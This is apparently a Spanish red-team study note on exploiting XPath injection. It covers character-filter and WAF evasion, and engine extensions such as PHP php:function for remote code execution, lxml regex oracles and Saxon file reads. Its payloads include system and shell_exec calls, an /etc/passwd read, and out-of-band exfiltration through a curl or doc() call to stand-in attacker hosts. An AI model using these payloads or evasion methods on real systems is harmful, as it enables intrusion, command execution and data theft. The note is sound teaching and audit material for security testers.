---
tags:
  - Web/Red-Team
  - XPath
  - Pentesting/Explotacion
Descripción: "Sustituir cada token prohibido por un equivalente de la librería estándar, y exprimir lo que el motor concreto añade — incluido php:function, que da RCE"
Fecha de actualización: 2026-12-27
Nota previa: "[[05 - XPath ciega y basada en tiempo]]"
Nota siguiente: "[[07 - Arsenal de herramientas XPath]]"
Area: "[[XPath Injection.base|XPath Injection]]"
---

Lo que separa al profesional es explotar **a pesar de los filtros**, y exprimir lo que el motor concreto permite. En XPath hay dos capas que evadir —el **filtro de aplicación** (allowlist/blacklist de caracteres) y el **WAF**— y una tercera dimensión que casi nadie explora: <mark style="background: #ADCCFFA6;">las funciones que el motor añade por encima del lenguaje, que es donde está la diferencia entre leer un XML y ejecutar comandos</mark>.

# Saltar el filtro de aplicación

El blacklist típico bloquea `' " / @ = * [ ] ( )` (ver [[08 - Prevención de XPath Injection|prevención]]). Sustituciones por elemento, todas con funciones de la librería estándar de XPath 1.0:

| Bloqueado | Sustituto | Nota |
| - | - | - |
| `=` | `contains(a,b)` · `starts-with(a,b)` · `not(a != b)` | Las tres devuelven booleano |
| `=` (numérico) | `>` y `<` combinados, o `not(a>b) and not(a<b)` | Solo con operandos numéricos |
| `or` (keyword) | `\|` (unión de node-sets) hace de `or` en contexto de ruta | No en un predicado |
| `and` (keyword) | Predicados anidados `[..][..]` | `[a][b]` ≡ `[a and b]` |
| `'` o `"` (una de las dos) | La otra | Lo primero que hay que probar |
| `1=1` / patrones obvios | `true()` · `/*` (node-set no vacío → *truthy*) | Ver la regla de `boolean()` abajo |
| Nombres de nodo | `*`, `node()`, `/*[1]`, `name()` | Navegación sin nombrar nada |
| Espacios | El tokenizer no los exige alrededor de operadores ni paréntesis | `or(1)=(1)` |

> [!important]+ El truco de la veracidad implícita: no hace falta ningún `=`
> La especificación define `boolean()` así: <mark style="background: #8000E1A6;">*"a node-set is true if and only if it is non-empty"*</mark> y *"a string is true if and only if its length is non-zero"*. Y `or`/`and` convierten cada operando con `boolean()`. Consecuencia directa: **cualquier expresión que devuelva algo no vacío es un `true`**, sin un solo operador de comparación.
> ```xpath
> ' or /* or '                     ← node-set no vacío → true
> ' or name(/*[1]) or '            ← cadena no vacía → true
> ' or substring(//password,1,1) or '  ← true si el nodo existe y no está vacío
> ```
> La tercera línea es además un **oráculo de existencia sin `=`**: cierto si el nodo tiene contenido, falso si no. Con eso se puede hacer *schema walking* entero en un objetivo que filtre el signo igual.

> [!warning]+ Comillas bloqueadas: el caso duro, y la corrección de un mito
> Si el filtro bloquea `'` **y** `"`, en **XPath 1.0** fabricar un literal de cadena es muy limitado: hay que <mark style="background: #FFB86CA6;">reutilizar valores de nodos existentes</mark> (`name(/*[1])`, `//title/text()`, atributos conocidos) o trabajar en contexto numérico.
>
> Muchos cheatsheets ofrecen `codepoints-to-string(104)` como solución universal. <mark style="background: #FF5582A6;">No lo es: **XPath 1.0 no tiene ninguna función de conversión a/desde code point**</mark> — ni `codepoints-to-string` ni `string-to-codepoints`. Verificado contra la Recomendación del W3C: su biblioteca central (§4) no las incluye. Solo existen en XPath 2.0+, es decir, prácticamente solo en Saxon. Contra PHP, lxml, Java o .NET, ese `payload` falla por ausencia de la función, no por el filtro.
>
> Lo que **sí** funciona en 1.0 sin comillas: `translate()` sobre una cadena que ya tengas, y la aritmética de `substring()` sobre nodos del documento.

# Evasión de WAF

<mark style="background: #ADCCFFA6;">A diferencia de la SQLi, los WAF rara vez modelan sintaxis XPath</mark>: el `OWASP Core Rule Set` tiene familias para SQLi (`942*`), XSS (`941*`) y RCE (`932*`), no una de XPath. Lo que produce un efecto contraintuitivo y muy explotable:

> [!success]+ Tu payload de XPath se bloquea por parecerse a una SQLi
> `' or '1'='1` casa con reglas de SQLi, no de XPath. <mark style="background: #FFB86CA6;">Reescribirlo con sintaxis que **solo** existe en XPath lo cuela</mark>, porque no hay firma que lo describa:
> ```text
> ' or '1'='1            ← bloqueado: huele a SQLi
> ' or count(/*)>0 or '  ← pasa: ninguna regla de SQLi contempla count(/*)
> ' or /* or '           ← pasa: 3 caracteres, puntuación de anomalía mínima
> ```
> Es la aplicación directa de la mecánica de **puntuación acumulativa** del CRS que se explica en [[03 - Identificación de filtros y defensas|la nota de identificación de filtros]]: el objetivo no es evitar una firma concreta, sino no acumular puntos.

Cuando sí hay una firma específica:

- **Encoding en la capa HTTP**: URL-encoding y *double URL-encoding* (`%2527` → `%27` → `'`). Ataca al parser del WAF, no al de XPath.
- **Encoding por entidades XML**: <mark style="background: #8000E1A6;">si la entrada atraviesa un parser XML antes de la evaluación XPath</mark>, codificar caracteres como entidades (`&#x27;` = `'`, `&#x6f;r` = `or`) rompe el patrón que busca el WAF pero el parser XML lo decodifica antes de la consulta. Es la misma idea que el [bypass por XML encoding de PortSwigger](https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding), y solo aplica cuando hay esa capa intermedia.
- **Cambiar de ubicación**: si el WAF solo inspecciona el cuerpo, mueve el valor a la query string, a una cabecera o a un JSON anidado.

# La tercera dimensión: lo que añade el motor

Identificado el motor ([[01 - Detección de XPath Injection|nota 01]]), el repertorio cambia por completo. Esto es lo que de verdad decide el techo del ataque.

## PHP: `php:function` — de XPath injection a RCE

<mark style="background: #FF5582A6;">El vector de mayor impacto del sub-tema, y el que falta en todo el material público</mark>. PHP permite registrar funciones del lenguaje como funciones XPath:

```php
$xpath = new DOMXPath($doc);
$xpath->registerNamespace("php", "http://php.net/xpath");
$xpath->registerPhpFunctions();            // ← sin argumentos: SIN RESTRICCIONES
$nodes = $xpath->query("//book[php:functionString('substr', title, 0, 3) = 'PHP']");
```

El manual lo describe como *"This method enables the ability to use PHP functions within XPath expressions"*, y su propio ejemplo comenta la llamada sin argumentos como *"Register PHP functions (no restrictions)"*. Si la aplicación hace eso **y** concatena entrada de usuario en la consulta, una XPath inyectada ejecuta PHP arbitrario:

```xpath
' or php:function('system','id') or '
' or php:functionString('file_get_contents','/etc/passwd') or '
' or php:function('shell_exec','curl http://attacker/$(whoami)') or '
```

| Pieza | Valor exacto |
| - | - |
| URI del namespace | `http://php.net/xpath` |
| Prefijo convencional | `php` |
| Función con node-set | `php:function('nombre', args)` |
| Función con cadena | `php:functionString('nombre', args)` |
| Disponible desde | PHP 5.3.0 |
| Variante por namespace (PHP 8.4+) | `registerPhpFunctionNS($uri, $name, $callable)` |

> [!danger]+ Dos condiciones, y una asimetría que conviene conocer
> El vector **solo** existe si la aplicación llama a `registerPhpFunctions()` y el prefijo `php` está registrado (o lo registra tu propia inyección, si controlas lo suficiente de la expresión). Es decir: no es un fallo de PHP, es un fallo de configuración de la aplicación — pero cuando está, <mark style="background: #FF5582A6;">convierte una extracción de datos en ejecución remota de código</mark>. Por eso el `grep` de `registerPhpFunctions` es lo primero que hay que correr en una auditoría de código PHP con XPath ([[01 - Detección de XPath Injection|nota 01]]).
>
> La asimetría: la página del manual de `XSLTProcessor::registerPHPFunctions` **sí** lleva aviso de seguridad (ver [[02 - Explotación de XSLT - lectura, SSRF y RCE|la nota de XSLT]]), mientras que la de `DOMXPath::registerPhpFunctions` **no tiene ninguna caja de advertencia**. El mismo peligro, documentado la mitad de bien — lo que explica por qué se ve en código real.

Es, con mucha probabilidad, la clase del [`CVE-2026-44962`](https://nvd.nist.gov/vuln/detail/CVE-2026-44962) de Plesk (CVSS **9.9**), donde una XPath injection lleva a *"execute arbitrary operating system commands"*.

## Python lxml: regex de EXSLT, activada por defecto

lxml declara soportar *"XPath 1.0, XSLT 1.0 and the EXSLT extensions"*, y sobre la regex: *"By default, XPath supports regular expressions in the EXSLT namespace"*, con el parámetro `regexp` que *"defaults to True"*. <mark style="background: #FFB86CA6;">Es decir: un motor "1.0" con un primitivo de expresiones regulares disponible sin que el desarrollador haga nada</mark>. La función es `re:test()`, no `matches()`:

```xpath
' or re:test(//user[1]/password, '^a') or '          ← oráculo por regex
' or re:test(name(/*[1]), '^[a-m]') or '             ← búsqueda binaria sobre nombres
```

Para la extracción ciega esto es un regalo: una regex con clases de caracteres hace en **una** petición lo que el `substring-before` de la [[05 - XPath ciega y basada en tiempo|nota 05]] hace en varias, y esquiva por completo el problema de la comparación numérica.

## Saxon y motores 2.0/3.1

Si el error dice `net.sf.saxon.trans.XPathException`, se abren las funciones que no existen en 1.0:

| Función | Qué consigue |
| - | - |
| `doc()` / `document()` | <mark style="background: #FFB86CA6;">Peticiones salientes: SSRF y exfiltración out-of-band</mark> |
| `unparsed-text()` | <mark style="background: #FFB86CA6;">Lectura de ficheros arbitrarios del servidor</mark> |
| `matches()` | Regex nativa |
| `codepoints-to-string()` | Fabricar caracteres **sin comillas** |
| `string-to-codepoints()` | Comparación numérica directa de caracteres |

```xpath
' or unparsed-text('/etc/passwd') or '
' or doc(concat('http://',//user[1]/password,'.attacker.oast.fun/')) or '
```

<mark style="background: #8000E1A6;">El segundo `payload` es la exfiltración OOB completa en una sola petición</mark>: embebe el dato en el subdominio consultado. Es lo que convierte una extracción ciega de horas en una instantánea — y lo que automatiza el modo out-of-band de XCat.

> [!important]+ Principio de evasión
> El blacklist es **finito**; el espacio de representaciones equivalentes es prácticamente **infinito**. Contra un WAF por firmas no ofusques el `payload` conocido — usa una sintaxis que su parser no contemple. Y antes de cualquier ofuscación: <mark style="background: #FF5582A6;">identifica el motor</mark>, porque la mitad de los `payloads` que circulan no son evadibles ni bloqueables, simplemente no existen en el lenguaje que tienes delante. Idéntico a la regla de 2026 en [[05 - Bypass de caracteres comunes|SQLi]] y [[04 - Evasión de filtros en LDAP Injection|LDAP]].

> [!info]+ Fuentes
> `boolean()` y conversión de tipos: [XPath 1.0 §4.3 (W3C)](https://www.w3.org/TR/1999/REC-xpath-19991116/#section-Boolean-Functions); ausencia de funciones de code point verificada en [§4 Core Function Library](https://www.w3.org/TR/1999/REC-xpath-19991116/#corelib) · [`DOMXPath::registerPhpFunctions` (PHP Manual)](https://www.php.net/manual/en/domxpath.registerphpfunctions.php) y [`registerPhpFunctionNS`](https://www.php.net/manual/en/domxpath.registerphpfunctionns.php) · regex EXSLT: [lxml — XPath and XSLT](https://lxml.de/xpathxslt.html) · funciones 2.0+: [XPath 3.1 (W3C)](https://www.w3.org/TR/xpath-31/) y [*"Hacking XPath 2.0"* (Forbes & Siddharth, Black Hat EU 2012)](https://media.blackhat.com/bh-eu-12/Siddharth/bh-eu-12-Siddharth-Xpath-WP.pdf) · [OWASP — XPATH Injection](https://owasp.org/www-community/attacks/XPATH_Injection).
